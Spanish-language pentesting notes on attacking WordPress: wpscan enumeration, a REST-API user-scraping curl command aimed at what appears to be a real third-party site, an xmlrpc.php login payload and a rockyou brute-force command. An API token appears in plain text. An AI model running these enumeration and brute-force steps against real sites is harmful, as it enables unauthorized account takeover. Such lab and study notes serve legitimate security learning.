

cuando sabes que se esta corriendo con wordPress podemos ver que puglins y que vulnerabilidades publicas existen entonces gracias wps-scan podemos verlo de la siguiente manera 

# reconocimiento básico 

> solo no mostrar información sobre el WordPress que esta corriendo

`wpscan http://localhost:31337/` 

> para ver posibles vuls usamos 

`wpscan http://localhost:31337/ -e vp,u  `

> pero tenemos el problema que no nos muestra mucho por que nos pide un api token  

 `wpscan --url http://localhost:31337/ -e vp,u --api-token="lLuM2aaE2kNp2qCRmBvJmCHNMF06V03pc7Rw9G3pZGY"`


--- 

# Usuarios

hay un ruta que puede ser vulnerable a lectura de usuarios que luego pueden ser bueno para un ataque de fuerza bruta

`curl -s -X GET "https://www.tuposicionamientoweb.net/wp-json/wp/v2/Users" | grep -o '"name":"[^"]*"' | sed 's/"name":"\(.*\)"/\1/'
`
 
---
# Plugins 

Directory listing 

dado de que no podamos ver todos los plugins desde wpscan usaremos la siguiente ruta para ver si lo podemos ver desde el navegador 

`/wp-content/pluqins`


---- 

codigo fuente

> muchas veces en la pagina principal podemos ver en el código fuente nombres de plugins lo cual puede ser una ventaja 


``` bash
curl -s -X GET "http://localhost:31337/" | grep -oP 'plugins/\K[^/]+' | sort -u 
``` 


---


# Ataque 

---

## xmlrpc.php


**xmlrpc.php**. Este archivo es una característica de WordPress que permite la comunicación entre el sitio web y aplicaciones externas utilizando el protocolo **XML-RPC**.

El archivo xmlrpc.php es utilizado por muchos plugins y aplicaciones móviles de WordPress para interactuar con el sitio web y realizar diversas tareas, como publicar contenido, actualizar el sitio y obtener información.



lo ataquemos  a partir de una petición por POST y un archivo 


````
<?xml version="1.0" encoding="UTF-8"?>
<methodCall> 
<methodName>wp.getUsersBlogs</methodName> 
<params> 
<param><value>\{\{your username\}\}</value></param> 
<param><value>\{\{your password\}\}</value></param> 
</params> 
</methodCall>
```` 


en la que podemos a partir de la informacion que pudimos sacar de wpscan  podemos sacar la contraseña a partir del recurso con un script de sh 

o con wpscan podemos usar 



`wpscan --url http://localhost:31337/ -U wil -P /usr/share/wordlists/rockyou.txt`

----
